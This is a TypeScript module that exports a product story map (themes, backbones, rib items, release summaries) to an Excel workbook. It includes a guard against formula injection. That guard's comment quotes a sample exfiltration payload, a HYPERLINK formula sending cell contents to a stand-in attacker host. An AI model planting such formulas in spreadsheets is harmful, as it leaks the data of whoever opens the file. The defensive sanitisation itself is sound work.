// Copyright (C) 2026 William W. Davis, MSPM, PMP. All rights reserved.
// Licensed under the GNU General Public License v3.0.
// See LICENSE file in the project root for full license text.

import { sessionGeneration } from '../account/sessionEnd';
import type { Product, RibItem, SizeMapping } from '../types';
import type { Workbook, Cell, FillPattern, CellValue } from 'exceljs';
import { forEachRib } from './ribHelpers';
import { excelMissingCell, missingSizeLabel } from './missingSize';
import {
  getRibItemPoints,
  getRibItemPercentComplete,
  getPointsForRelease,
  getReleasePercentComplete,
  getCoreNonCorePointsForRelease,
} from './calculations';
import { currentAllocations } from './progressRule';
import { getReconciliationRows } from './reconciliation';

const THEME_FILL_COLORS: Record<string, string> = {
  blue:    'FFDBEAFE',
  teal:    'FFCCFBF4',
  violet:  'FFEDE9FE',
  rose:    'FFFFE4E6',
  amber:   'FFFEF3C7',
  emerald: 'FFD1FAE5',
  indigo:  'FFE0E7FF',
  orange:  'FFFFEDD5',
};
const DEFAULT_FILL_COLOR = 'FFF3F4F6';

function argbFill(argb: string): FillPattern {
  return { type: 'pattern', pattern: 'solid', fgColor: { argb } };
}

/**
 * Neutralize Excel/CSV formula-injection (CWE-1236).
 *
 * If a string cell value starts with `=`, `+`, `-`, `@`, TAB, or CR, Excel
 * will evaluate it as a formula on open. A user naming a theme
 * `=HYPERLINK("https://attacker/?d="&A1,"Click")` produces a workbook that
 * can exfiltrate data when opened by a colleague. Per Microsoft's documented
 * mitigation, prefixing such strings with a single quote `'` opts the cell
 * out of formula evaluation; the prefix character is not rendered in Excel.
 *
 * Non-string values pass through unchanged so numeric points and percentages
 * remain numeric (formula-injection only applies to text-typed cells).
 */
function safeCell(v: unknown): unknown {
  if (typeof v !== 'string') return v;
  return /^[=+\-@\t\r]/.test(v) ? `'${v}` : v;
}

/** Rib Items' column count: the theme group rows merge across all of them. */
const RIB_ITEM_COLUMNS = 10;

/**
 * Themes & Backbones (v0.54.2; first sheet and renamed from "Backbone Items" in
 * v0.54.3): every theme and backbone with its description, in the order the
 * Map shows them. Unlike Rib Items, which is built rib by rib, this walks the themes
 * themselves, so a theme with no backbones and a backbone with no ribs still appear.
 * A theme row (shaded like Rib Items' theme rows) carries the theme's own description;
 * each backbone row repeats its theme's name in column A so the sheet can be filtered.
 */
function addThemesAndBackbonesSheet(workbook: Workbook, product: Product): void {
  const ws = workbook.addWorksheet('Themes & Backbones');
  ws.columns = [{ width: 25 }, { width: 30 }, { width: 80 }];

  const title = ws.addRow([safeCell(product.name)]);
  title.font = { bold: true, size: 16 };
  ws.addRow([]);
  const header = ws.addRow(['Theme', 'Backbone', 'Description']);
  header.font = { bold: true };
  header.eachCell((cell: Cell) => { cell.fill = argbFill(DEFAULT_FILL_COLOR); });
  ws.views = [{ state: 'frozen', ySplit: 3 }];

  for (const theme of product.themes) {
    const themeRow = ws.addRow([safeCell(theme.name), '', safeCell(theme.description ?? '')]);
    themeRow.font = { bold: true };
    const fill = argbFill(THEME_FILL_COLORS[theme.color ?? ''] ?? DEFAULT_FILL_COLOR);
    for (const col of [1, 2, 3]) themeRow.getCell(col).fill = fill;
    themeRow.getCell(3).alignment = { wrapText: true, vertical: 'top' };

    for (const backbone of theme.backboneItems) {
      const row = ws.addRow([
        safeCell(theme.name),
        safeCell(backbone.name),
        safeCell(backbone.description ?? ''),
      ]);
      row.getCell(3).alignment = { wrapText: true, vertical: 'top' };
    }
  }
}

/** The Size cell: the label, or a label the size list no longer holds, marked. Its Points cell is 0. */
function sizeCell(size: RibItem['size'] | undefined, sizeMapping: SizeMapping[]): string {
  const missing = missingSizeLabel(size, sizeMapping);
  return missing ? excelMissingCell(missing) : (size ?? '');
}

/**
 * Rib Items: one row per rib, with a theme group row before each theme. The detail
 * sheet, so it comes last (v0.54.3).
 */
function addRibItemsSheet(workbook: Workbook, product: Product): void {
  // Description (v0.54.2) sits just before Notes, so columns A–H keep their places.
  const ws1 = workbook.addWorksheet('Rib Items');
  ws1.columns = [
    { width: 20 },
    { width: 22 },
    { width: 35 },
    { width: 12 },
    { width: 26 },  // Size: fits the marker on a missing label, “XXXL” (not in size list)
    { width: 8 },
    { width: 12 },
    { width: 40 },
    { width: 60 },
    { width: 80 },
  ];

  // Row 1: project name title
  const ws1Title = ws1.addRow([safeCell(product.name)]);
  ws1Title.font = { bold: true, size: 16 };
  // Row 2: blank spacer
  ws1.addRow([]);

  // Row 3: column headers
  const headerRow = ws1.addRow([
    'Theme', 'Backbone', 'Rib Item', 'Category', 'Size', 'Points', '% Complete', 'Release(s)', 'Description', 'Notes',
  ]);
  headerRow.font = { bold: true };
  headerRow.eachCell((cell: Cell) => { cell.fill = argbFill(DEFAULT_FILL_COLOR); });
  ws1.views = [{ state: 'frozen', ySplit: 3 }];

  // Build release lookup: id → { name, order }
  const releaseMap = new Map<string, { name: string; order: number }>(
    product.releases.map(r => [r.id, { name: r.name, order: r.order }]),
  );

  let currentThemeId = '';

  forEachRib(product, (rib, { theme, backbone }) => {
    // Insert theme group header row on theme boundary
    if (theme.id !== currentThemeId) {
      currentThemeId = theme.id;
      const groupRow = ws1.addRow([]);
      const rowNum: number = groupRow.number;
      ws1.mergeCells(rowNum, 1, rowNum, RIB_ITEM_COLUMNS);
      const cell: Cell = ws1.getCell(rowNum, 1);
      // safeCell returns unknown (formula-injection guard); ExcelJS wants CellValue.
      cell.value = safeCell(theme.name) as CellValue;
      cell.font = { bold: true };
      cell.fill = argbFill(THEME_FILL_COLORS[theme.color ?? ''] ?? DEFAULT_FILL_COLOR);
    }

    const points = getRibItemPoints(rib, product.sizeMapping);
    const pct = getRibItemPercentComplete(rib, product.sprints);

    // Build release(s) string sorted by release order
    let releaseStr = 'Unassigned';
    if (rib.releaseAllocations.length > 0) {
      releaseStr = [...currentAllocations(rib)]
        .sort((a, b) => {
          const oa = releaseMap.get(a.releaseId)?.order ?? 0;
          const ob = releaseMap.get(b.releaseId)?.order ?? 0;
          return oa - ob;
        })
        .map(alloc => {
          const rName = releaseMap.get(alloc.releaseId)?.name ?? alloc.releaseId;
          return `${rName} (${alloc.percentage}%)`;
        })
        .join(', ');
    }

    const dataRow = ws1.addRow([
      safeCell(theme.name),
      safeCell(backbone.name),
      safeCell(rib.name),
      safeCell(rib.category),
      safeCell(sizeCell(rib.size, product.sizeMapping)),
      points,
      pct / 100,
      safeCell(releaseStr),
      safeCell(rib.description ?? ''),
      safeCell(rib.notes ?? ''),
    ]);

    // Description and Notes cells: wrap text, anchor to top (columns 9 and 10)
    dataRow.getCell(9).alignment = { wrapText: true, vertical: 'top' };
    dataRow.getCell(10).alignment = { wrapText: true, vertical: 'top' };

    // % Complete cell: percentage format + conditional fill (column 7)
    const pctCell: Cell = dataRow.getCell(7);
    pctCell.numFmt = '0%';
    if (pct === 100) {
      pctCell.fill = argbFill('FFD1FAE5'); // light green
    } else if (pct > 0) {
      pctCell.fill = argbFill('FFFEF3C7'); // light yellow
    }
  });
}

/** Release Summary: one row per release, then the same lines Insights shows. */
function addReleaseSummarySheet(workbook: Workbook, product: Product): void {
  const ws2 = workbook.addWorksheet('Release Summary');
  ws2.columns = [
    { width: 25 },  // Release
    { width: 14 },  // Total Points
    { width: 14 },  // % Complete
    { width: 14 },  // Core Points
    { width: 16 },  // Non-Core Points
    { width: 14 },  // Target Date
  ];

  // Row 1: project name title
  const ws2Title = ws2.addRow([safeCell(product.name)]);
  ws2Title.font = { bold: true, size: 16 };
  // Row 2: blank spacer
  ws2.addRow([]);

  // Row 3: column headers
  const relHeader = ws2.addRow([
    'Release', 'Total Points', '% Complete', 'Core Points', 'Non-Core Points', 'Target Date',
  ]);
  relHeader.font = { bold: true };
  relHeader.eachCell((cell: Cell) => { cell.fill = argbFill(DEFAULT_FILL_COLOR); });
  ws2.views = [{ state: 'frozen', ySplit: 3 }];

  const sortedReleases = product.releases.slice().sort((a, b) => a.order - b.order);
  for (const release of sortedReleases) {
    const totalPoints = getPointsForRelease(product, release.id);
    const pctComplete = getReleasePercentComplete(product, release.id);
    const { core, nonCore } = getCoreNonCorePointsForRelease(product, release.id);
    const relRow = ws2.addRow([
      safeCell(release.name),
      totalPoints,
      pctComplete / 100,
      core,
      nonCore,
      safeCell(release.targetDate ?? ''),
    ]);
    relRow.getCell(3).numFmt = '0%';
  }

  // The same lines the Insights table shows, so this sheet adds up to the project too.
  for (const row of getReconciliationRows(product)) {
    const line = ws2.addRow([
      row.label,
      row.points,
      row.percentComplete === null ? '' : row.percentComplete / 100,
      row.core,
      row.nonCore,
      '',
    ]);
    line.getCell(3).numFmt = '0%';
    if (row.kind === 'total') line.font = { bold: true };
  }
}

// ExcelJS is supplied by the dynamically-imported module (see downloadExcelExport).
// Its module bag has no clean static type at this boundary, so the parameter stays
// `any`; everything it produces is re-annotated (Workbook / Cell) below.
// eslint-disable-next-line @typescript-eslint/no-explicit-any -- dynamically-imported ExcelJS module bag, typed at the call boundary
export async function buildExcelWorkbook(product: Product, ExcelJS: any): Promise<Workbook> {
  const workbook = new ExcelJS.Workbook();

  // Sheet order, high level to detail (v0.54.3): what is being built, then when and
  // how far along, then the rib-by-rib detail. Excel opens on the first sheet.
  addThemesAndBackbonesSheet(workbook, product);
  addReleaseSummarySheet(workbook, product);
  addRibItemsSheet(workbook, product);

  return workbook;
}

/**
 * Downloads `product` as an Excel file. `session` is the account session of the page the export was asked for on: when
 * it has ended before the file is ready, there is no file. Null for a product of this browser, which belongs to none:
 * its file always comes. ⚠️ Never `sessionGeneration()` read here at the start: from
 * a session's end until its page goes, that is already the next session's.
 */
export async function downloadExcelExport(product: Product, session: number | null): Promise<void> {
  // Dynamic import keeps ExcelJS (~1 MB) out of the initial bundle
  // eslint-disable-next-line @typescript-eslint/no-explicit-any -- dynamic import interop: module shape varies by default/namespace
  const mod = await import('exceljs') as any;
  const ExcelJS = mod.default ?? mod;
  const workbook = await buildExcelWorkbook(product, ExcelJS);
  const buffer = await workbook.xlsx.writeBuffer();
  if (session !== null && sessionGeneration() !== session) return;
  const blob = new Blob([new Uint8Array(buffer as ArrayBuffer)], {
    type: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
  });
  const timestamp = new Date().toISOString().replace(/[:.]/g, '-').slice(0, 19);
  const filename = `${product.name.replace(/[^a-zA-Z0-9]/g, '_')}_storymap_${timestamp}.xlsx`;
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = filename;
  a.click();
  URL.revokeObjectURL(url);
}
